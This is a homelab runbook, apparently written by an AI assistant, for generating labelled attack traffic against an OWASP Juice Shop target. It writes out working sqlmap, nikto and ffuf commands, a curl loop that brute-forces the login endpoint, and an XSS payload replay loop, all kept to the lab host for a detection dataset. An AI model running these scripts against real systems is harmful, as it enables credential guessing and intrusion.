# Runbook: lab attack runs B–F (and G)

You run these yourself on your own homelab, against the Juice Shop lab target only. Everything is already
built and tested by the smoke run s1 and benign run A. This is the mechanical procedure.

**Hard rules (CLAUDE.md):** tools hit only `juice-shop.homelab.internal` on the lab entry point
`traefik-lab.kube-system.svc.cluster.local:8100`. Never another host, never the internet. Be present for
each run.

## The shape of a run

A run is a folder `deploy/attack-lab/runs/<id>/` of Jobs (trafficgen + one tool), plus two one-line edits to
`deploy/attack-lab/kustomization.yaml`. Argo CD does the rest.

1. **Write the folder** (copy s1, change the tool).
2. **Dry-run** it (server + Pod Security as a Pod).
3. **Start the capture** in one terminal (it waits for the run's pods).
4. **Commit the start** (lists the folder + bumps the run id → Argo CD restarts Juice Shop, then runs the Jobs).
5. **Watch.** The capture ends when the Jobs finish and prints the completeness check.
6. **Commit the end** (remove the folder from the kustomization → Argo CD prunes the Jobs).
7. **Featurize:** `go run ./cmd/featurize traefik -run <id>`.

## Per-run ids and tools

| Run | id | Tool Job | Target in Juice Shop | Pacing |
|---|---|---|---|---|
| B | b1 | sqlmap | `q` of `/rest/products/search` | `--batch --threads 1 --delay 1`, no `--dump` |
| C | c1 | nikto | whole app | `-Pause 1 -maxtime 600` |
| D | d1 | ffuf | path fuzzing, `/lists/common.txt` | `-rate 20 -t 2` |
| E | e1 | login brute force (curl loop) | `POST /rest/user/login` | 1s sleep, 3 users × 50 passwords |
| F | f1 | xss-replay | `q` of the search API | curl loop, `/lists/XSS-Jhaddix.txt`, fixed sleep |
| G | g1 | all of the above, staggered | — | 20 min |

Every tool Job reuses the s1 **trafficgen** Job (so each run has benign + attack traffic) and the
**tools-check** security context (user 10001, `/tmp` emptyDir, `timeout` wrapper mapping 124→0).

## Step 1 — write the folder (example: run B, sqlmap)

```bash
cd ~/underattack
mkdir -p deploy/attack-lab/runs/b1

# benign trafficgen, 15 min, own seed
sed -e 's/-s1/-b1/g; s/run: s1/run: b1/g' \
    -e 's/activeDeadlineSeconds: 300/activeDeadlineSeconds: 1200/' \
    -e 's/-duration=2m/-duration=15m/; s/-seed=1/-seed=3/' \
    deploy/attack-lab/runs/s1/trafficgen.yaml > deploy/attack-lab/runs/b1/trafficgen.yaml
```

Then write the tool Job. Start from `runs/s1/tools-check.yaml` (it has the correct security context, the
`attack-tools` image digest, the `/tmp` volume and the `timeout` wrapper) and replace the command. For sqlmap:

```yaml
# deploy/attack-lab/runs/b1/sqlmap.yaml — copy tools-check.yaml, rename to sqlmap-b1, run/source: b1 / sqlmap,
# keep the whole securityContext, volumes and image. Replace only the args block with:
          command: [sh, -c]
          args:
            - |
              timeout 840 sqlmap \
                -u "$TARGET/rest/products/search?q=test" \
                --batch --threads 1 --delay 1 \
                --technique=BEUST --level=2 --risk=1 \
                -H "Host: juice-shop.homelab.internal" \
                -t /tmp/traffic.txt --flush-session
              status=$?; [ "$status" -eq 124 ] && status=0; exit "$status"
```

`-t /tmp/traffic.txt` makes sqlmap log every request as `HTTP request [#N]`; the capture counts those for its
completeness check. `TARGET` is the same env var as in tools-check: `http://traefik-lab.kube-system.svc.cluster.local:8100`.

The other tools follow the same template — only the command changes:

- **nikto:** `timeout 600 nikto -h juice-shop.homelab.internal -p 8100 -Display V -Pause 1 -maxtime 540`
  with a `hostAliases` entry mapping `juice-shop.homelab.internal` to traefik-lab's ClusterIP
  (nikto connects to the vhost name, which does not resolve in-cluster; `-Display V` is what makes
  it print the `+ N requests made in ...` count line). See `runs/c1/nikto.yaml` for the full Job.
  Note (L18): nikto's count is an upper bound — its unroutable probes (no Host header) never reach
  the Ingress and are never logged, so the capture checks nikto one-sided.
- **ffuf:** `timeout 540 ffuf -u "$TARGET/FUZZ" -H "Host: juice-shop.homelab.internal" -w /lists/common.txt -rate 20 -t 2 -mc all -o /tmp/ffuf.json -of json`.
  Count the results with `grep -o '"input":' | wc -l`, **not** `"status":` — the JSON carries one
  extra `"status"` key outside the results, so the status count overcounts by exactly 1 (measured
  in d1: reported 4753 vs the 4752-entry wordlist, all captured).
- **hydra / login brute force (run E):** hydra's `http-post-form` fights with Juice Shop's JSON body, so the
  reliable path is a curl loop — see the copy-paste block below. Easier to read and to review than hydra escaping.
- **xss-replay (run F):** a shell loop over `/lists/XSS-Jhaddix.txt` — see the copy-paste block below.

## Step 1b — copy-paste args for the two fiddly tools

Both reuse `tools-check.yaml` (same security context, image, `/tmp` volume). Copy it, rename the Job
(`login-e1`, `xss-f1`), set `run`/`source` labels, and replace **only** the `command`/`args` block with one of
these. `TARGET` is already set to `http://traefik-lab.kube-system.svc.cluster.local:8100` and
`H='Host: juice-shop.homelab.internal'` is the header every request needs.

**Run E — login brute force** (`source: hydra`, so featurize labels it an attack). Juice Shop's login is
`POST /rest/user/login` with a JSON body; a wrong password returns **401**, a right one **200**. The loop tries a
small user list against the top passwords and prints one `status NNN` line per attempt (the capture counts those):

```yaml
          command: [sh, -c]
          args:
            - |
              H="Host: juice-shop.homelab.internal"
              users="admin@juice-sh.op jim@juice-sh.op bender@juice-sh.op"
              timeout 840 sh -c '
                head -n 50 /lists/xato-net-10-million-passwords-1000.txt | while read -r pw; do
                  for u in '"$users"'; do
                    code=$(curl -s -o /dev/null -w "%{http_code}" -H "'"$H"'" \
                      -H "Content-Type: application/json" \
                      --data "{\"email\":\"$u\",\"password\":\"$pw\"}" \
                      "$TARGET/rest/user/login")
                    echo "status $code"
                    sleep 1
                  done
                done'
              s=$?; [ "$s" -eq 124 ] && s=0; exit "$s"
```

**Pre-test E before the run** (one throwaway pod, confirms the endpoint answers 401 as expected):

```bash
kubectl run login-pretest -n attack-lab --rm -it --restart=Never \
  --image=ghcr.io/ivanwe2/underattack-attack-tools:2afdc781b21d206e99aa2c21848c9af2eab67a50@sha256:de3fa26f4edf25f6d88d5e22f1f0dfc572aee22a3c4096c86458e1c08e014b0a \
  --overrides='{"spec":{"securityContext":{"runAsNonRoot":true,"runAsUser":10001}}}' \
  -- sh -c 'curl -s -o /dev/null -w "%{http_code}\n" \
    -H "Host: juice-shop.homelab.internal" -H "Content-Type: application/json" \
    --data "{\"email\":\"admin@juice-sh.op\",\"password\":\"wrong\"}" \
    http://traefik-lab.kube-system.svc.cluster.local:8100/rest/user/login'
# expect: 401
```

**Run F — xss-replay** (`source: xss-replay`). One payload per line into the search query, URL-encoded by curl's
`--data-urlencode` with `-G` (turns it into `?q=<encoded>`):

```yaml
          command: [sh, -c]
          args:
            - |
              H="Host: juice-shop.homelab.internal"
              timeout 540 sh -c '
                while read -r payload; do
                  [ -z "$payload" ] && continue
                  code=$(curl -s -o /dev/null -w "%{http_code}" -G -H "'"$H"'" \
                    --data-urlencode "q=$payload" \
                    "$TARGET/rest/products/search")
                  echo "status $code"
                  sleep 1
                done < /lists/XSS-Jhaddix.txt'
              s=$?; [ "$s" -eq 124 ] && s=0; exit "$s"
```

Both print `status NNN` per request, exactly like `tools-check`, so the capture's completeness check already
knows how to count them (it counts `status NNN` lines that aren't `000`).

**Point the kustomization at the run** (two edits in `deploy/attack-lab/kustomization.yaml`):
- under `resources:`, add `  - runs/b1`
- in the patch at the bottom, change `underattack.dev/run: a1` → `b1`
- list every file of the folder in `runs/b1/kustomization.yaml` (copy `runs/s1/kustomization.yaml`, add `sqlmap.yaml`).

## Step 2 — dry-run

```bash
kubectl apply --dry-run=server -n attack-lab -k deploy/attack-lab/ | grep -E "job|deployment"

# Pod Security is enforced on Pods, not Jobs (P5 lesson), so a bad security context passes the line above and
# only fails when the pod starts. This checks every Job in the run folder as a Pod up front — change b1 to the run:
kubectl kustomize deploy/attack-lab/runs/b1/ | python3 -I -c '
import sys, yaml, json
for d in yaml.safe_load_all(sys.stdin):
    if not d or d.get("kind") != "Job": continue
    t = d["spec"]["template"]
    print(json.dumps({"apiVersion":"v1","kind":"Pod",
        "metadata":{"name":"psscheck-"+d["metadata"]["name"],"labels":t["metadata"].get("labels",{})},
        "spec":t["spec"]}))
' | kubectl create --dry-run=server -n attack-lab -f - -o name
# expect one "pod/psscheck-..." line per Job, no error. A PSS violation prints the exact field to fix.
```

## Step 3–6 — run it

```bash
# terminal 1: capture (waits for run=b1 pods, follows both Traefik pods, checks completeness)
python3 scripts/lab-capture.py b1 --run-timeout 1500

# terminal 2: start — one commit
git add deploy/attack-lab/runs/b1 deploy/attack-lab/kustomization.yaml
git commit -m "chore: start lab run B (b1), benign + sqlmap"
git push
# (Argo CD polls ~3 min; click Refresh in its UI to start now)

# watch terminal 1. When it prints "COMPLETE", end the run — one commit:
#   remove "  - runs/b1" from kustomization.yaml (leave the patch at b1)
git commit -am "chore: end lab run B (b1)"
git push
```

## Step 7 — featurize

```bash
go run ./cmd/featurize traefik -run b1
# -> data/processed/lab-b1.features.csv.gz, labelled attack for the tool's pod IP, benign for trafficgen
```

## Notes

- **Login brute force uses a curl loop, not hydra** (Step 1b): hydra's `http-post-form` collides with Juice Shop's
  JSON body. The loop is slower but fully reviewable and labels the same way (`source: hydra` kept the plan's name,
  or rename to `login` — just add it to `labLabels` in `cmd/featurize/lab.go` if you rename).
- **If a run isn't COMPLETE** (a gap between captured and reported), don't use it — rerun with a new id (b2).
- **Rate caps are deliberate:** a 2-vCPU node and Juice Shop have to keep up. Don't raise threads/rate.
- **Memory:** watch `free -h` on the host during the first tool run; the node RAM is small.
- Ask me to review any Job manifest you write, the capture output, or the featurized result — I can help with
  all of that.
